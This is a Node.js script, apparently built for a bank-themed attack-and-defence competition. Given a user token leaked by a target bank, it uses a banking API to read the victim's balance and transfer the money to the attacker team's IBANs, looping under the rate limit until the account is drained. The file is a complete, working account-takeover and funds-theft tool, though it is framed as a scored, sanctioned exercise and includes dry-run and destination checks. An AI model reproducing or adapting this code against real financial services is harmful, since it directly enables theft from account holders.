// Half-2 tool. Given a user token LEAKED by a target bank, move that user's money to one of OUR team
// IBANs via the master bank API (the sanctioned "a leaked token = full control" exploit). Safeguards:
//  - only accepts a user token (mbu-...), never the system token;
//  - the destination can ONLY be one of our own team IBANs (loaded from the git-ignored secrets);
//  - DRY-RUN by default: it shows the plan and moves nothing unless you pass --go;
//  - paced at 3 actions/min; every write carries an Idempotency-Key; the token is never printed in full.
// Usage:
//   node drain.js "mbu-....."                 # dry run: show whose account it is and what we would take
//   node drain.js "mbu-....." --go            # actually send min(balance, max) to our team IBAN [0]
//   node drain.js "mbu-....." --go --iban 3 --max 2000 --loop   # repeat as the 5-min limit refills
import crypto from 'node:crypto';
import { setTimeout as sleep } from 'node:timers/promises';
import { Pacer } from './bankclient.js';
import { loadTeamIbans, maskIban } from './ibans.js';

const MASTER = (process.env.MASTER_URL || 'https://bank.kyber.vc').replace(/\/$/, '');
const args = process.argv.slice(2);
const token = args.find((a) => !a.startsWith('--')) || '';
const opt = (n, d) => { const i = args.indexOf('--' + n); return i >= 0 ? args[i + 1] : d; };
const GO = args.includes('--go');
const LOOP = args.includes('--loop');
if (!/^mbu-/.test(token)) { console.error('refused: pass a leaked USER token (mbu-...). The system token (mbs-) is not accepted.'); process.exit(2); }
const IBANS = loadTeamIbans();
const DEST = IBANS[Number(opt('iban', 0)) % IBANS.length];
const MAXC = Math.round(parseFloat(opt('max', '2000')) * 100); // most to send per transfer (default 2000 EUR = premium 5-min cap)
const pacer = new Pacer(3);
const maskTok = (t) => t.slice(0, 8) + '…' + t.slice(-3);
const eur = (c) => (c / 100).toFixed(2);

async function api(method, path, body) {
  await pacer.wait();
  const headers = { Authorization: `Bearer ${token}`, Accept: 'application/json' };
  if (body) { headers['Content-Type'] = 'application/json'; headers['Idempotency-Key'] = crypto.randomUUID(); }
  const res = await fetch(MASTER + path, { method, headers, body: body ? JSON.stringify(body) : undefined, signal: AbortSignal.timeout(12000) });
  const j = await res.json().catch(() => null);
  return { status: res.status, data: j && j.data, error: j && j.error };
}

(async () => {
  console.log(`token ${maskTok(token)} -> our IBAN ${maskIban(DEST)} | master ${MASTER} | ${GO ? 'LIVE' : 'DRY RUN'}\n`);
  const me = await api('GET', '/v1/me');
  if (me.status !== 200 || !me.data) { console.error(`token rejected (${me.status} ${me.error?.code || ''}). It may be revoked or from a reset sheet.`); process.exit(1); }
  console.log(`this token is user ${me.data.user_id} (${me.data.role}, ${me.data.status}) at bank ${me.data.bank_id}`);
  if (DEST && me.data.bank_id && IBANS.includes(DEST) === false) { console.error('internal: destination is not a team IBAN'); process.exit(2); }

  for (let round = 1; ; round++) {
    const accs = await api('GET', `/v1/users/${me.data.user_id}/accounts`);
    const acct = (accs.data?.items || accs.data || []).find((a) => a.owner_id === me.data.user_id && String(a.status).toUpperCase() === 'ACTIVE') || (accs.data?.items || [])[0];
    if (!acct) { console.log('no account on this token.'); break; }
    const bal = Number(acct.balance_minor) || 0;
    console.log(`\n[round ${round}] their account ${acct.iban?.slice(0, 8)}… balance ${eur(bal)} EUR`);
    if (bal <= 0) { console.log('nothing left to take.'); break; }
    const amount = Math.min(bal, MAXC);
    if (!GO) { console.log(`DRY RUN: would send ${eur(amount)} EUR to our IBAN ${maskIban(DEST)} (re-run with --go). Stops here.`); break; }
    const t = await api('POST', '/v1/transfers', { from_account_id: acct.account_id, to_iban: DEST, amount_minor: amount });
    if (t.status >= 200 && t.status < 300) {
      console.log(`SENT ${eur(amount)} EUR -> ${maskIban(DEST)}  (tx ${t.data?.transaction_id || t.data?.id || '?'})  *** scored, verify at portal ***`);
    } else if (t.error?.code === 'limit') {
      const lower = Math.floor(amount / 2);
      console.log(`limit hit for ${eur(amount)}; the 5-min cap is lower. Re-run with --max ${eur(lower)} (or wait ~5 min).`);
      break;
    } else { console.log(`refused: ${t.status} ${t.error?.code || ''} ${t.error?.message || ''}`); break; }
    if (!LOOP) break;
    console.log('waiting ~5 min for the limit to refill (Ctrl-C to stop)…');
    await sleep(5 * 60000 + 5000);
  }
  console.log('\ndone. Money counts only once it is on our team IBAN — confirm at the portal.');
})().catch((e) => { console.error('error:', e.message); process.exit(1); });
